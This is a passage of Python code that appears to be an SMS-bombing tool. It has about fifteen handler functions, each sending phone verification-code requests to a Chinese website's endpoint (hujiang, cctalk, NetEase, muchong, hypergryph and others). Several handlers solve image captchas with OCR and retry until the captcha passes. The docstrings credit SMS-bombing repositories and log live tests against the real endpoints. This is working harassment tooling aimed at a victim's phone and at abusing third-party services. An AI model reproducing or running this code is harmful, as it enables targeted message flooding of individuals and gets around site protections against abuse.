               &sendtype=mobilemsgpwd&msgtype=1&captchaVersion=2
         -> {"Code":0,"Message":"OK","Data":{"IsValidate":true,"OauthRegister":false},...}  # 成功
         图形码错 -> {"Code":1004,"Message":"图片验证码错误",...}  → 换图重打（最多 8 轮）
         非法号 12345 -> {"Code":2112,"Message":"请输入正确的手机号"}（语义有效）

    成功判定：Code == 0。
    """
    try:
        import io
        import json as _json
        import re
        import time

        import requests
    except Exception as e:
        logger.info(f'hujiang失败：缺少 requests（{e}）')
        return None
    try:
        from site10 import _ocr_img
    except Exception as e:
        logger.info(f'hujiang失败：无法导入 OCR（{e}）')
        return None
    try:
        from PIL import Image
    except Exception:
        Image = None

    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': UA, 'Referer': 'https://pass.hujiang.com/'})

    def solve(img):
        txt = ''
        try:
            if Image is not None:
                im = Image.open(io.BytesIO(img)).convert('L')
                im = im.resize((im.width * 3, im.height * 3), Image.LANCZOS)
                buf = io.BytesIO()
                im.save(buf, format='PNG')
                txt = _ocr_img(buf.getvalue())
            else:
                txt = _ocr_img(img)
        except Exception as e:
            logger.info(f'hujiang 图码识别异常：{e}')
            return ''
        t = (txt.replace('÷', '/').replace('×', '*').replace('X', '*').replace('x', '*')
             .replace('−', '-').replace('–', '-').replace('＋', '+')
             .replace('=', '').replace('?', '').replace(' ', ''))
        m = re.search(r'(\d+)\s*([*/+\-])\s*(\d+)', t)
        if m:
            a, op, b = int(m.group(1)), m.group(2), int(m.group(3))
            val = a * b if op == '*' else a // b if op == '/' else a + b if op == '+' else a - b
            return str(val)
        return re.sub(r'[^0-9A-Za-z]', '', txt)[:4]

    for attempt in range(1, 9):
        try:
            r = s.get('https://captcha.yeshj.com/api_v2?w=200&h=96&t=%d' % int(time.time() * 1000), timeout=15)
            d = _json.loads(re.search(r'\{.*\}', r.text).group(0))
            tok = d['token']
            img_url = ('https:' + d['img']) if d['img'].startswith('//') else d['img']
            img = s.get(img_url, timeout=15).content
        except Exception as e:
            logger.info(f'hujiang取图异常：{e}')
            return None
        ans = solve(img)
        logger.info(f'hujiang 图形码 OCR：{ans!r}')
        if not ans:
            continue
        if dry_run:
            logger.info('hujiang dry-run 通过（取到图形码并可 OCR）')
            return None
        try:
            r = s.post('https://pass.hujiang.com/Handler/UCenter.json?action=SendMsg',
                       data={'mobile': '+86-' + phone, 'imgcode': ans, 'token': tok,
                             'sendtype': 'mobilemsgpwd', 'msgtype': 1, 'captchaVersion': 2},
                       headers={'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
                                'Origin': 'https://pass.hujiang.com'}, timeout=15)
            body = r.text
        except Exception as e:
            logger.info(f'hujiang提交异常：{e}')
            return None
        logger.info(f'----hujiang{mask_phone(phone)}----：{body[:200]}')
        try:
            j = r.json()
        except Exception:
            j = {}
        if str(j.get('Code')) == '0':
            return body
        msg = str(j.get('Message') or '')
        if '1004' in body or '验证码错误' in msg:
            logger.info(f'hujiang 第{attempt}轮图形码错误，换图')
            continue
        logger.info(f'hujiang失败：{msg[:100]}')
        return None
    logger.info('hujiang失败：图形码 8 轮未过')
    return None


def cctalk(tab, browser, phone, dry_run=True):
    """171 CCtalk（pass.cctalk.com）——来自 GitHub uernamezzj/SMS-Bombing
    「短信通道实收审计」plugins.py 的 hujiang handler（沪江/CCtalk 共用 UCenter，审计 REAL）。

    2026-12-24 实测流程：
      1) GET https://captcha.yeshj.com/api_v2?w=200&h=96&t=<ms>（Referer: https://pass.cctalk.com/）
         -> var HJCaptcha = {"img":"//captcha.yeshj.com/image?token=...&w=200&h=96","token":"..."};
      2) GET 图片 → PIL 灰度放大 3 倍 → ddddocr → 4 位字符或算式（如 9x0=？）→ 求值/取字符
      3) GET https://pass.cctalk.com/intraApi/v1/sms/send
           ?action=SendMsg&mobile=+86-<手机号>&imgcode=<答案>&token=<token>
           &sendtype=mobilemsgpwd&msgtype=1&captchaVersion=2
         -> {"Code":0,"Message":"OK","Data":{"IsValidate":true,"OauthRegister":false},...}    # 成功
         图形码错 -> {"Code":1004,"Message":"图片验证码错误"} → 换图重打（最多 8 轮）
         非法号 12345 -> {"Code":2112,"Message":"请输入正确的手机号"}

    CCtalk 这侧只吃 GET（沪江侧是 POST UCenter.json）；成功判定 Code == 0。
    """
    try:
        import io
        import json as _json
        import re
        import time

        import requests
    except Exception as e:
        logger.info(f'cctalk失败：缺少 requests（{e}）')
        return None
    try:
        from site10 import _ocr_img
    except Exception as e:
        logger.info(f'cctalk失败：无法导入 OCR（{e}）')
        return None
    try:
        from PIL import Image
    except Exception:
        Image = None

    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': UA, 'Referer': 'https://pass.cctalk.com/'})

    def solve(img):
        txt = ''
        try:
            if Image is not None:
                im = Image.open(io.BytesIO(img)).convert('L')
                im = im.resize((im.width * 3, im.height * 3), Image.LANCZOS)
                buf = io.BytesIO()
                im.save(buf, format='PNG')
                txt = _ocr_img(buf.getvalue())
            else:
                txt = _ocr_img(img)
        except Exception as e:
            logger.info(f'cctalk 图码识别异常：{e}')
            return ''
        t = (txt.replace('÷', '/').replace('×', '*').replace('X', '*').replace('x', '*')
             .replace('−', '-').replace('–', '-').replace('＋', '+')
             .replace('=', '').replace('?', '').replace('？', '').replace(' ', ''))
        m = re.search(r'(\d+)\s*([*/+\-])\s*(\d+)', t)
        if m:
            a, op, b = int(m.group(1)), m.group(2), int(m.group(3))
            val = a * b if op == '*' else a // b if op == '/' else a + b if op == '+' else a - b
            return str(val)
        return re.sub(r'[^0-9A-Za-z]', '', txt)[:4]

    for attempt in range(1, 9):
        try:
            r = s.get('https://captcha.yeshj.com/api_v2?w=200&h=96&t=%d' % int(time.time() * 1000), timeout=15)
            d = _json.loads(re.search(r'\{.*\}', r.text).group(0))
            tok = d['token']
            img_url = ('https:' + d['img']) if d['img'].startswith('//') else d['img']
            img = s.get(img_url, timeout=15).content
        except Exception as e:
            logger.info(f'cctalk取图异常：{e}')
            return None
        ans = solve(img)
        logger.info(f'cctalk 图形码 OCR：{ans!r}')
        if not ans:
            continue
        if dry_run:
            logger.info('cctalk dry-run 通过（取到图形码并可 OCR）')
            return None
        try:
            r = s.get('https://pass.cctalk.com/intraApi/v1/sms/send',
                      params={'action': 'SendMsg', 'mobile': '+86-' + phone, 'imgcode': ans,
                              'token': tok, 'sendtype': 'mobilemsgpwd', 'msgtype': 1,
                              'captchaVersion': 2}, timeout=15)
            body = r.text
        except Exception as e:
            logger.info(f'cctalk提交异常：{e}')
            return None
        logger.info(f'----cctalk{mask_phone(phone)}----：{body[:200]}')
        try:
            j = r.json()
        except Exception:
            j = {}
        if str(j.get('Code')) == '0':
            return body
        msg = str(j.get('Message') or '')
        if '1004' in body or '验证码错误' in msg:
            logger.info(f'cctalk 第{attempt}轮图形码错误，换图')
            continue
        logger.info(f'cctalk失败：{msg[:100]}')
        return None
    logger.info('cctalk失败：图形码 8 轮未过')
    return None


def neteasecg(tab, browser, phone, dry_run=True):
    """173 网易云游戏（n.cg.163.com）——来自 GitHub uernamezzj/SMS-Bombing
    「短信通道实收审计」sources.json 的 netease_cg 源（审计 REAL，received=1；
    注：本号当时被易盾标记 RATE_HARD，「首枪 {} 成功、二枪 403」）。

    2026-12-24 实测（随机号 + 非法号 12345 双测）：
      POST https://n.cg.163.com/api/v1/phone-captchas/86-<手机号>
        JSON: {"etc": {"validate": ""}}
        -> HTTP 200  {}                                     # 成功（空 JSON 就是成功）
        非法号 12345 -> HTTP 400 {"data":{},"errcode":1101,"errmsg":"invalid phone",
                                  "errmsgcn":"请输入正确的手机号码"}
        审计注：易盾风控触发后可能回 403 / need_yidun_validate_fail_enough

    成功判定：HTTP 200 且 response 是空 JSON 对象 {}。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'neteasecg失败：缺少 requests（{e}）')
        return None

    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
    URL = 'https://n.cg.163.com/api/v1/phone-captchas/86-' + phone
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'User-Agent': UA,
        'Accept': '*/*',
        'Accept-Language': 'zh-CN,zh;q=0.9',
        'Content-Type': 'application/json',
    })

    if dry_run:
        try:
            r = s.get('https://n.cg.163.com/', timeout=10)
            logger.info(f'neteasecg dry-run 通过（接口连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'neteasecg dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post(URL, json={'etc': {'validate': ''}}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'neteasecg失败：请求异常 {e}')
        return None

    logger.info(f'----neteasecg{mask_phone(phone)}----：{r.status_code} {body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if r.status_code == 200 and j == {}:
        return body
    logger.info(f'neteasecg失败：{r.status_code} {str(j)[:160]}')
    return None


def juhe(tab, browser, phone, dry_run=True):
    """174 聚合数据（juhe.cn）——来自 GitHub uernamezzj/SMS-Bombing
    「短信通道实收审计」sources.json 的 juhe 源（REAL / BROWSER_ONLY，
    login_url https://www.juhe.cn/register，审计注：浏览器注册页点发送 code:1 短信验证码发送成功）。

    2026-12-24 实测（浏览器，随机号；非法号 12345 校验）：
      页面 https://www.juhe.cn/register
        input#mobilephone 手机号 / input#mobile_checked 协议勾选 / input#reg_smsbtn 获取验证码
        勾协议 → 点 #reg_smsbtn → jQuery 发 PUT /sendsms  {mobile, codeType=21}
        -> {"code": 1, "reason": "短信验证码发送成功", "result": {"index": 60}}
        非法号 12345 → checkMobileUsed 先拒（按钮保持「获取验证码」，不会调 /sendsms）
      坑：纯 HTTP 直接 PUT /sendsms 会回 {"code":-1,"info":"验证码发送失败，请刷新重试"}（缺浏览器前置），
         所以按审计的做法走浏览器；tab.listen 抓不到这次 XHR，就 hook XMLHttpRequest 记下 responseText。

    成功判定：/sendsms 响应 JSON 的 code == 1。
    """
    import time as _time
    try:
        import json as _json
        import requests  # noqa
    except Exception as e:
        logger.info(f'juhe失败：缺少依赖（{e}）')
        return None

    try:
        tab.get('https://www.juhe.cn/register', timeout=40)
    except Exception as e:
        logger.info(f'juhe失败：打开注册页异常 {e}')
        return None

    tel = None
    for _ in range(20):
        _time.sleep(1)
        tel = _find(tab, 'css=#mobilephone', timeout=2)
        if tel:
            break
    if not tel:
        logger.info('juhe失败：未找到手机号输入框')
        return None
    btn = _find(tab, 'css=#reg_smsbtn', timeout=5)
    if not btn:
        logger.info('juhe失败：未找到获取验证码按钮')
        return None
    if dry_run:
        logger.info('juhe dry-run 通过（找到手机号输入框 / 协议框 / 获取验证码按钮）')
        return None

    try:
        try:
            tel.input(phone)
        except Exception:
            tab.run_js("var e=document.querySelector('#mobilephone'); if(e) e.value=%s;" % _json.dumps(phone))
        _time.sleep(0.3)
        tab.run_js("var e=document.querySelector('#mobile_checked'); if(e&&!e.checked) e.click();")
        # XHR hook：记录 /sendsms 的 responseText（tab.listen 抓不到这次 XHR）
        tab.run_js(
            "window.__juhecap=window.__juhecap||[];"
            "(function(){var oo=XMLHttpRequest.prototype.open,os=XMLHttpRequest.prototype.send;"
            "XMLHttpRequest.prototype.open=function(m,u){this.__m=m;this.__u=u;return oo.apply(this,arguments);};"
            "XMLHttpRequest.prototype.send=function(b){var x=this;"
            "x.addEventListener('load',function(){try{window.__juhecap.push({u:x.responseURL||x.__u,s:x.status,t:(x.responseText||'').slice(0,500)});}catch(e){}});"
            "return os.apply(x,arguments);};})();"
        )
        _click(tab, btn)
        text = None
        end = _time.time() + 15
        while _time.time() < end:
            _time.sleep(0.5)
            try:
                cap = tab.run_js('return JSON.stringify((window.__juhecap||[]).filter(function(x){return (x.u||"").indexOf("sendsms")>=0}))')
                arr = _json.loads(cap) if cap else []
            except Exception:
                arr = []
            if arr:
                text = arr[0].get('t')
                break

        if not text:
            try:
                v = btn.attr('value') or ''
            except Exception:
                v = ''
            logger.info(f'juhe失败：没抓到 /sendsms 响应（按钮={v[:30]}）')
            return None

        logger.info(f'----juhe{mask_phone(phone)}----：{text[:300]}')
        try:
            j = _json.loads(text)
        except Exception:
            return text
        if str(j.get('code')) == '1':
            return text
        logger.info(f'juhe失败：{j.get("reason") or j.get("info") or j.get("code")}')
        return None
    except Exception as e:
        logger.info(f'juhe失败：流程异常 {type(e).__name__}: {e}')
        return None


def tanwan(tab, browser, phone, dry_run=True):
    """177 贪玩游戏（tanwan.com）——来自旧爆破仓库 Pochinki98/SMS-Bomber-web 的 api.php 清单
    （尚未被此前 1404 / GETAPI 清单覆盖的新 URL），JSONP 明文发码接口。

    2026-12-24 实测（随机号 + 非法号 12345 双测）：
      GET https://www.tanwan.com/api/reg_json_2019.php?act=3&phone=<手机号>
          &callback=jQuery112005094453070699978_1639928758626
        -> jQuery...( {"status":200} )                      # 成功
        非法号 12345 -> jQuery...( {"status":303,"msg":"请输入正确的手机格式"} )
        同 IP 连续换新号再打仍 200（没有出现首枪后要验证码）

    成功判定：JSONP 内 status == 200。
    """
    try:
        import json
        import re

        import requests
    except Exception as e:
        logger.info(f'tanwan失败：缺少 requests（{e}）')
        return None

    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
    URL = 'https://www.tanwan.com/api/reg_json_2019.php'
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': UA})

    if dry_run:
        try:
            r = s.get('https://www.tanwan.com/', timeout=10)
            logger.info(f'tanwan dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'tanwan dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.get(URL, params={'act': '3', 'phone': phone,
                               'callback': 'jQuery112005094453070699978_1639928758626'}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'tanwan失败：请求异常 {e}')
        return None

    logger.info(f'----tanwan{mask_phone(phone)}----：{body[:200]}')
    try:
        m = re.search(r'\{.*\}', body)
        j = json.loads(m.group(0)) if m else {}
    except Exception:
        return None
    if str(j.get('status')) == '200':
        return body
    logger.info(f'tanwan失败：{j.get("msg") or j.get("status")}')
    return None


def qzrc(tab, browser, phone, dry_run=True):
    """178 大泉州人才网（swx.qzrc.com）——来自旧爆破仓库 Pochinki98/SMS-Bomber-web
    的 api.php 清单（此前 1404 / GETAPI 清单未覆盖的 URL）。

    2026-12-24 实测（随机号 + 非法号 12345 双测）：
      GET https://swx.qzrc.com/home/sendnote?phone=<手机号>&code=&imgid=%E2%80%98%20alt=
        -> {"Code":-10,"Message":"已发送"}                      # 成功
        非法号 12345 -> {"Code":-5,"Message":"请填写正确的手机号"}
        （不带 imgid 参数同样成功，本实现只传 phone/code；无图形码，纯 HTTP GET）

    成功判定：Message == "已发送"（Code 为 -10）。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'qzrc失败：缺少 requests（{e}）')
        return None

    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
    URL = 'https://swx.qzrc.com/home/sendnote'
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': UA})

    if dry_run:
        try:
            r = s.get('https://www.qzrc.com/', timeout=10)
            logger.info(f'qzrc dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'qzrc dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.get(URL, params={'phone': phone, 'code': ''}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'qzrc失败：请求异常 {e}')
        return None

    logger.info(f'----qzrc{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if str(j.get('Message')) == '已发送':
        return body
    logger.info(f'qzrc失败：{j.get("Message") or j.get("Code")}')
    return None


def muchong(tab, browser, phone, dry_run=True):
    """179 小木虫（muchong.com）——来自 GitHub uernamezzj/SMS-Bombing
    「短信通道实收审计」sources.json 的 muchong 源（审计时 QUOTA_OUT：无同号冷却，
    总量配额约 23 条/时段，撞了 code:98）。2026-12-24 配额已恢复，实测可发。

    2026-12-24 实测（随机号 + 非法号 12345 双测）：
      1) 先 GET https://muchong.com/ 拿 session cookie（关键！不带 cookie 时回
         {"code":"0","msg":""} —— 实际没发）
      2) POST https://muchong.com/bbs/api.php?ac=sendsms&type=login&in_xmc=1&rd=<ms>
         form: tel=<手机号>&rcode=0&tel_num=1&smssubmit=1
         -> {"code":"0","msg":"短信发送成功","res":{"rcode":"7ot87"},...}     # 成功
         非法号 12345 -> {"code":"95","msg":"手机格式有误。"}

    成功判定：code == "0" 且 msg 含「短信发送成功」。
    """
    try:
        import time as _time

        import requests
    except Exception as e:
        logger.info(f'muchong失败：缺少 requests（{e}）')
        return None

    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': UA, 'Referer': 'https://muchong.com/'})

    try:
        r0 = s.get('https://muchong.com/', timeout=15)
        logger.info(f'muchong 首页 {r0.status_code}，cookies={len(s.cookies)}')
    except Exception as e:
        logger.info(f'muchong失败：打开首页异常 {e}')
        return None
    if dry_run:
        logger.info('muchong dry-run 通过（首页可打开、拿到 session cookie）')
        return None

    try:
        r = s.post('https://muchong.com/bbs/api.php',
                   params={'ac': 'sendsms', 'type': 'login', 'in_xmc': '1',
                           'rd': str(int(_time.time() * 1000))},
                   data={'tel': phone, 'rcode': '0', 'tel_num': '1', 'smssubmit': '1'},
                   timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'muchong失败：请求异常 {e}')
        return None

    logger.info(f'----muchong{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if str(j.get('code')) == '0' and '短信发送成功' in str(j.get('msg')):
        return body
    logger.info(f'muchong失败：{j.get("msg") or j.get("code")}')
    return None


def jiemo(tab, browser, phone, dry_run=True):
    """180 芥末留学（jiemo.net）——注册页「手机号 + 图文验证码 + 手机验证码」，
    来自旧 MessageMachine 浏览器脚本清单里的 https://www.jiemo.net/home/member/showregister.html。

    2026-12-24 实测（纯 HTTP + ddddocr）：
      1) GET https://www.jiemo.net/home/member/showregister.html → session cookie
      2) GET https://www.jiemo.net/member/verify.html → 4 位 PNG 图文码 → ddddocr
      3) POST https://www.jiemo.net/index.php/member/send_tel.html
           sendType=1 & areaCode=0086 & tel=<手机号> & verify=<图文码>
         -> 文本 "2"    # 成功
            文本 "-1"   # 手机号不正确（12345 双测）
            文本 "7"    # 图文验证码错误 → 换图重打
            文本 "1"    # 单日发送验证码次数超过限制
            文本 "8"    # 今天的短信次数已经达到最大
    图文码是普通 4 位字符（ddddocr 一把过）。

    成功判定：响应文本 strip == "2"。
    """
    try:
        import re

        import requests
    except Exception as e:
        logger.info(f'jiemo失败：缺少 requests（{e}）')
        return None
    try:
        from site10 import _ocr_img
    except Exception as e:
        logger.info(f'jiemo失败：无法导入 OCR（{e}）')
        return None

    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': UA,
                      'Referer': 'https://www.jiemo.net/home/member/showregister.html'})
    try:
        r = s.get('https://www.jiemo.net/home/member/showregister.html', timeout=15)
    except Exception as e:
        logger.info(f'jiemo失败：打开注册页异常 {e}')
        return None

    for attempt in range(1, 6):
        try:
            img = s.get('https://www.jiemo.net/member/verify.html', timeout=15).content
        except Exception as e:
            logger.info(f'jiemo取图文码异常：{e}')
            return None
        ans = re.sub(r'[^0-9A-Za-z]', '', _ocr_img(img))
        logger.info(f'jiemo 图文码 OCR：{ans!r}')
        if not ans:
            continue
        if dry_run:
            logger.info('jiemo dry-run 通过（注册页 + 图文码可取且可 OCR）')
            return None
        try:
            r = s.post('https://www.jiemo.net/index.php/member/send_tel.html',
                       data={'sendType': '1', 'areaCode': '0086', 'tel': phone, 'verify': ans},
                       timeout=15)
            txt = (r.text or '').strip()
        except Exception as e:
            logger.info(f'jiemo发码异常：{e}')
            return None
        logger.info(f'----jiemo{mask_phone(phone)}----：{txt[:120]}')
        if txt == '2':
            return txt
        if txt == '7':
            logger.info(f'jiemo 第{attempt}轮图文码错误，换图')
            continue
        logger.info(f'jiemo失败：状态 {txt[:60]}')
        return None
    logger.info('jiemo失败：图文码 5 轮未过')
    return None


def danke(tab, browser, phone, dry_run=True):
    """183 蛋壳（apis.danke001.com）——来自 GitHub joyear08/sms-boom 的 sms.py
    （2025 新清单 250 个 send_XXX 请求，捕获请求后重放筛出）。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      POST https://apis.danke001.com/auth/app/official/sms/send/v1
           JSON {"phone": "<手机号>"}  (app 端 okhttp UA)
        -> {"code":200,"msg":null,"data":"手机验证码发送成功"}      # 成功
        非法号 12345 -> {"msg":"手机号格式不正确","code":500}

    成功判定：code == 200 且 data 含「手机验证码发送成功」。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'danke失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'Authorization': '',
        'Content-Type': 'application/json',
        'Accept-Encoding': 'gzip',
        'User-Agent': 'okhttp/4.9.0',
    })

    if dry_run:
        try:
            r = s.get('https://apis.danke001.com/', timeout=10)
            logger.info(f'danke dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'danke dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://apis.danke001.com/auth/app/official/sms/send/v1',
                   json={'phone': phone}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'danke失败：请求异常 {e}')
        return None

    logger.info(f'----danke{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 200 and '手机验证码发送成功' in str(j.get('data')):
        return body
    logger.info(f'danke失败：{j.get("msg") or j.get("code")}')
    return None


def jiuwei(tab, browser, phone, dry_run=True):
    """184 聚微（dpapi.jiuwei.cloud）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      POST https://dpapi.jiuwei.cloud/app/sendRegisterSms
           JSON {"data": {"mobile": "<手机号>"}}
        -> {"code":"200","message":"处理成功","data":"验证码发送成功！！"}   # 成功
        非法号 12345 -> {"code":"400","message":"请输入正确的手机号格式！"}

    成功判定：code == "200" 且 data 含「验证码发送成功」。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'jiuwei失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'Content-Type': 'application/json',
        'User-Agent': ('Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) '
                       'AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 '
                       'Mobile Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)'),
    })

    if dry_run:
        try:
            r = s.get('https://dpapi.jiuwei.cloud/', timeout=10)
            logger.info(f'jiuwei dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'jiuwei dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://dpapi.jiuwei.cloud/app/sendRegisterSms',
                   json={'data': {'mobile': phone}}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'jiuwei失败：请求异常 {e}')
        return None

    logger.info(f'----jiuwei{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if str(j.get('code')) == '200' and '验证码发送成功' in str(j.get('data')):
        return body
    logger.info(f'jiuwei失败：{j.get("message") or j.get("code")}')
    return None


def ixingoo(tab, browser, phone, dry_run=True):
    """185 ixingoo（xapp.ixingoo.com）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      POST https://xapp.ixingoo.com/xapp/sms/sendCode
           form {"userName": "<手机号>", "version": "1.0.0"}
        -> {"status":"1000","message":"短信验证码已发送成功","result":null}   # 成功
        非法号 12345 -> {"status":"1010","message":"手机号码错误，目前只支持中国大陆手机号"}

    成功判定：status == "1000"。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'ixingoo失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'appVersion': '3.4.3',
        'osType': '2',
        'phTypeName': 'iPA2375',
        'phOSVersion': '14',
        'Content-Type': 'application/x-www-form-urlencoded',
        'User-Agent': 'okhttp/3.12.13',
    })

    if dry_run:
        try:
            r = s.get('https://xapp.ixingoo.com/', timeout=10)
            logger.info(f'ixingoo dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'ixingoo dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://xapp.ixingoo.com/xapp/sms/sendCode',
                   data={'userName': phone, 'version': '1.0.0'}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'ixingoo失败：请求异常 {e}')
        return None

    logger.info(f'----ixingoo{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if str(j.get('status')) == '1000':
        return body
    logger.info(f'ixingoo失败：{j.get("message") or j.get("status")}')
    return None


def hypergryph(tab, browser, phone, dry_run=True):
    """186 鹰角网络（as.hypergryph.com）——来自 GitHub taji428/taji 的拓极测压页面
    （322 个 async send_sms_N 函数，用 stub fetch 捕获后随机号重放筛出）。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      POST https://as.hypergryph.com/general/v1/send_phone_code
           JSON {"phone": "<手机号>", "type": 2}
        -> {"msg":"OK","status":0,"type":"A"}          # 成功
        非法号 12345 -> {"msg":"手机号码有误","status":103,"type":"C1"}

    成功判定：status == 0。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'hypergryph失败：缺少 requests（{e}）')
        return None

    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36')
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'Accept': '*/*',
        'Accept-Language': 'zh-CN,zh-Hans;q=0.9',
        'Content-Type': 'application/json;charset=utf-8',
        'Origin': 'https://www.hypergryph.com',
        'Referer': 'https://www.hypergryph.com/',
        'User-Agent': UA,
    })

    if dry_run:
        try:
            r = s.get('https://www.hypergryph.com/', timeout=10)
            logger.info(f'hypergryph dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'hypergryph dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://as.hypergryph.com/general/v1/send_phone_code',
                   json={'phone': phone, 'type': 2}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'hypergryph失败：请求异常 {e}')
        return None

    logger.info(f'----hypergryph{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('status') == 0:
        return body
    logger.info(f'hypergryph失败：{j.get("msg") or j.get("status")}')
    return None


def jihuanshe(tab, browser, phone, dry_run=True):
    """187 集换社（api.jihuanshe.com）——来自 GitHub taji428/taji 的拓极测压页面
    （322 个 async send_sms_N 函数，用 stub fetch 捕获后随机号重放筛出）。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      POST https://api.jihuanshe.com/api/market/auth/send-sms
           form check_phone_exists=0&phone=<手机号>&region_code=%2B86
        -> {"message":"success"}                              # 成功
        非法号 12345 -> {"code":323,"error":"PHONE_IS_REQUIRED","msg":"当前手机号有误"}

    成功判定：message == success。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'jihuanshe失败：缺少 requests（{e}）')
        return None

    UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
          '(KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36')
    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({
        'Content-Type': 'application/x-www-form-urlencoded; charset=utf-8',
        'Accept': '*/*',
        'Accept-Language': 'zh-Hans-CN;q=1.0',
        'x-device-id': '3CB80B8B-579E-49DF-9090-EE9299DE31D',
        'User-Agent': UA,
    })

    if dry_run:
        try:
            r = s.get('https://www.jihuanshe.com/', timeout=10)
            logger.info(f'jihuanshe dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'jihuanshe dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://api.jihuanshe.com/api/market/auth/send-sms',
                   data={'check_phone_exists': '0', 'phone': phone, 'region_code': '+86'},
                   timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'jihuanshe失败：请求异常 {e}')
        return None

    logger.info(f'----jihuanshe{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if str(j.get('message')) == 'success':
        return body
